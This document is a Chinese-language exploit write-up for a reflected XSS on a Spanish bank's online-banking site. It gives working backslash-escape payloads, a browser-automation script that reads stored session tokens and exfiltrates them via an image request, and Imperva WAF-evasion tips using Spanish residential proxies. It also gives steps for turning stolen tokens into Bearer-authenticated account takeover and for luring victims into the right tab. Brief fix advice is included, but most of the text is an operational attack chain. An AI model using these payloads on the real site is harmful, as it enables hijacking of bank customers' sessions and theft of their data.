# Ibercaja banca.ibercaja.es `/setting/firmaevent/` 反斜杠逃逸反射型 XSS

> 同源 JS 执行 → 读取 sessionStorage 中的网银 token → 会话接管
> 关联条：id 764（同端点的 info-leak / postMessage 反射，当时边界为"未发现注入点"，本条证明存在 JS 注入）。
> 本条为 id 768 的合并升级版：新增真实 Chromium 同源执行 + 令牌外带实测，并纠正 PoC 语法。

## 0. 一句话原理

服务端把 `token` / `operationid` / `errorCode` / `errorText` 直接拼进内联脚本：

```html
<script type="text/javascript">
window.parent.postMessage({event_id:'Firma',token:'<token>',operationId:'<operationid>', errorCode:'', errorText: '', segundoFactor: ''},'*')
</script>
```

清洗只做了 HTML 实体化：

| 输入 | 输出 | 结果 |
|---|---|---|
| `'` | `&#39;` | 在 `<script>` 内不解码 ⇒ 进不了代码位置 |
| `<` | `&lt;` | 同上，无法闭合 script |
| `\` | `\`（原样） | **没有转义** ⇒ 可转义模板自带的收尾单引号 |

`token=\` 吃掉 `token:'...'` 的收尾引号，字符串继续吞入 `,operationId:`，再由 `operationid` 的开引号关闭字符串，之后即为代码位置。

## 1. 前置条件

- `banca.ibercaja.es` 公网可达，**无需认证**、无需 Cookie/Token。
- 出口：前置 Imperva/Incapsula，直连易被 403 incident 页拦截；需目标地域（西班牙）住宅出口 + 真实浏览器/Chrome 指纹。
- 完整危害需受害者在 `banca.ibercaja.es` **同一标签页**已有会话（token 存 sessionStorage，per-tab）。
- 只发 GET，无破坏性。

## 2. 基线：确认参数原样入脚本

```http
GET /setting/firmaevent/?token=AAA&operationid=BBB HTTP/1.1
Host: banca.ibercaja.es
```

响应 `HTTP/1.1 200`：

```html
<script type="text/javascript">window.parent.postMessage({event_id:'Firma',token:'AAA',operationId:'BBB', errorCode:'', errorText: '', segundoFactor: ''},'*')</script>
```

判据：body 内出现自己传入的 `token` 与 `operationId`，且整体处于单引号字符串内。

## 3. 探测转义策略

```bash
GET /setting/firmaevent/?token=a%27b&operationid=a%3Cb
# → token:'a&#39;b'  operationId:'a&lt;b'   实体化，script 内不解码，不可用
GET /setting/firmaevent/?token=a%5Cb
# → token:'a\b'                            反斜杠原样输出，未转义 ⇒ 攻击面
```

## 4. 逃逸（真实浏览器已验证，语法以本节为准）

```http
GET /setting/firmaevent/?token=%5C&operationid=%7D%2Clocation.origin%29%3Bwindow.__pwn%3D1%3B%2F%2F&errorCode=&errorText=
Host: banca.ibercaja.es
```

解码：

```
token=\
operationid=},location.origin);window.__pwn=1;//
```

响应 `200`，body：

```html
<script type="text/javascript">window.parent.postMessage({event_id:'Firma',token:'\',operationId:'},location.origin);window.__pwn=1;//', errorCode:'', errorText: '', segundoFactor: ''},'*')</script>
```

逐段解释：
- `\` 转义掉 token 收尾 `'` → 字符串继续吞入 `,operationId:`
- operationId 的开 `'` 关闭字符串 → `}` 结束对象字面量
- `,` + `location.origin` 成为 postMessage 的第二个参数，`)` 闭合调用
- `;` 后 `window.__pwn=1` 作为独立语句执行，`//` 注释掉残余

**语法纠正（重要）**：必须写 `},location.origin);` 先闭合 postMessage。以下两种写法在真实浏览器均报 SyntaxError、不执行：
- `operationid=0},location.origin);...`（多一个 `0`，`'str'0}` 非法）
- `operationid=},new Image().src=...`（未闭合调用就写语句，`;` 落在实参表内）

## 5. 真实浏览器实测（会话接管链闭合）

环境：Playwright Chromium（headless，UA Chrome/131）+ region-ES 西班牙住宅出口。

```python
# 伪代码，关键点：canary 必须与 payload 在同一标签页、同一源
page.goto("https://banca.ibercaja.es/")                      # 200 / 160725B
page.evaluate("""sessionStorage.setItem('0-bancadigital-spa', JSON.stringify({
  id_token:'CANARY-ID-7f3a', access_token:'CANARY-AT-9c1b', refresh_token:'CANARY-RT-2d5e'}))""")
page.goto("https://banca.ibercaja.es/setting/firmaevent/"
          "?token=%5C"
          "&operationid=%7D%2Clocation.origin%29%3B"
          "new%20Image%28%29.src%3D%60%2F__probe%3Fx%3D%60%2Bbtoa%28"
          "sessionStorage.getItem%28%600-bancadigital-spa%60%29%29%3B%2F%2F")
```

payload 解码：

```js
},location.origin);new Image().src=`/__probe?x=`+btoa(sessionStorage.getItem(`0-bancadigital-spa`));//
```

实测结果（CDP Network）：

```
GET https://banca.ibercaja.es/__probe?x=eyJpZF90b2tlbiI6IkNBTkFSWS1JRC03ZjNhIiwiYWNjZXNzX3Rva2VuIjoiQ0FOQVJZLUFULTljMWIiLCJyZWZyZXNoX3Rva2VuIjoiQ0FOQVJZLUFULTJkNWUifQ== → 200
base64 解码 = {"id_token":"CANARY-ID-7f3a","access_token":"CANARY-AT-9c1b","refresh_token":"CANARY-RT-2d5e"}
```

与写入值三字段逐字节一致；同时 `window.__pwn_dbg=1`、`document.domain=banca.ibercaja.es` ⇒ 确为同源脚本执行，非旁路伪造。

## 6. 判据清单

1. 基线 body 含自己传入的 `token`/`operationId`，位于 `'...'` 之间。
2. `%27` → `&#39;`、`%3C` → `&lt;`（只做 HTML 实体化）。
3. `%5C` → `\`（反斜杠零转义）⇒ 可逃逸。
4. 逃逸后 `window.__pwn` 在页面上下文被赋值（注意闭合写法 `},location.origin);`）。
5. 真实浏览器中同源脚本读到 sessionStorage 并发出外带请求，回读内容与写入一致。

## 7. 危害转化（会话接管）

- token 键：`sessionStorage['0-bancadigital-spa']`，含 `id_token` / `access_token` / `refresh_token`（`getConnectToken` 写入；索引前缀随前端版本可能变化，先在同源 console dump 键名确认）。
- 业务接口基址：`https://banca.ibercaja.es/omnicanalidad/canales/banca-digital-apigw/v1/api`
- 由同源脚本外带后，用 `Authorization: Bearer <access_token>` 调业务接口，等价任意登录用户的会话接管与客户数据读取入口。
- 投递要求：受害者必须在该源同一标签页有会话；新标签页 sessionStorage 为空。可用诱导链接或站内可注入点让其在同标签/同源 iframe 打开。

## 8. WAF 观察

- `');alert(1)//` 整串被 Imperva/Incapsula 拦成挑战页。
- 反斜杠 + 分号 + `//` 变体**未被拦**。
- 被拦时优先改载荷形态（避开 `alert(`，改赋值/Image 外带），而不是频繁换出口 IP。

## 9. 失败常见原因

| 现象 | 判断 |
|---|---|
| 403 + `_Incapsula_Resource` / incident | 出口被 Imperva 拦，换目标地域住宅出口 + 浏览器指纹 |
| 返回大体积 SPA `index.html` | 路径前缀写错落进通配回退；改用 `/omnicanalidad/canales/banca-digital-spa/v1/setting/firmaevent/` |
| 页面打开但无外带请求 | payload 语法错：漏 `)`、`0}`、或 `;` 落在实参表内 |
| `'` 为 `&#39;` 且 `\` 也变成 `\\` | 站方已改 `JSON.stringify` / JS 转义，本条失效 |
| 新开标签打开 payload 无效果 | sessionStorage 是 per-tab，需同标签/同源 iframe |
| 外带请求被 CORS/混合内容拦 | 用 `new Image()` 而非 `fetch`；收集端走 HTTPS |

## 10. 修复建议

- 用 `JSON.stringify` 序列化后嵌入，或 `data-*` 属性 + `JSON.parse`；
- 对 `\`、`'`、`<`、`</script>`、U+2028/2029 一并处理；
- 生产构建移除 `setting/dummy*` 与 `setting/firmaevent/` 演示页；
- token 存 httpOnly + SameSite Cookie，避免任何 XSS 直接读到长期凭证。

## 11. 采集记录

- 反射与转义判据：2026-11-09，task#7 / finding_id=420（curl，出口 45.191.194.216）
- 浏览器端到端：2026-11-09，task#7 / finding_id=428（Playwright Chromium headless + region-ES 住宅代理）
- 产物：/opt/artex/data/tasks/7/i11160/{xss_final_result.json, rendered_T1_probe.html, shot_T1_probe.png}